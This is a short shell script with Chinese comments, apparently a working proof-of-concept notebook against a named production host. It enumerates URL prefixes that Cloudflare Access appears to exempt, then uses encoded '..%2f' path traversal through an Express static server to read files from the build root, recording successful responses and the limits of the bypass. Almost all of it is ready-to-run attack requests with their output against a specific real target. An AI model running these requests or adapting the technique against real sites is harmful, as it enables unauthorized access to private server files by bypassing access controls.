# Cloudflare Access 前缀豁免 + Express static ../ → 读构建根
# 前置：curl --path-as-is 必须；直连时 --noproxy '*'
HOST=cms.dexscreener.com

# 0) 基线
curl -sS --noproxy '*' -D - -o /dev/null "https://$HOST/" | head -8
# HTTP/2 302  location: https://<team>.cloudflareaccess.com/cdn-cgi/access/login/...

# 1) 前缀枚举（返回源站特征即被 Access 放行）
for p in images static assets media uploads api Api API; do
  curl -sS --noproxy '*' -o /dev/null -w "$p %{http_code}\n" "https://$HOST/$p/zzz404probe"
done

# 2) 单级穿越：读构建根 package.json
curl -sS --noproxy '*' --path-as-is "https://$HOST/images/..%2fpackage.json"
#HTTP/2 200  content-type: application/json
#{"type":"commonjs"}

curl -sS --noproxy '*' --path-as-is "https://$HOST/Api/..%2fpackage.json"
#HTTP/2 200  content-type: application/json
#{"type":"commonjs"}

# 3) 另一文件 + 目录探测
curl -sS --noproxy '*' --path-as-is "https://$HOST/Api/..%2ffavicon.png" -o favicon.png
#HTTP/2 200  content-type: image/png  content-length: 708
curl -sS --noproxy '*' --path-as-is -o /dev/null -w '%{http_code}\n' "https://$HOST/Api/..%2fassets"
#301

# 4) 边界
curl -sS --noproxy '*' --path-as-is -o /dev/null -w '%{http_code}\n' "https://$HOST/Api/..%2f..%2fpackage.json"
#400   # Cloudflare 拦净上升两级
curl -sS --noproxy '*' --path-as-is -o /dev/null -w '%{http_code}\n' "https://$HOST/Api/..%2f.vite%2fmanifest.json"
#404   # serve-static dotfiles: ignore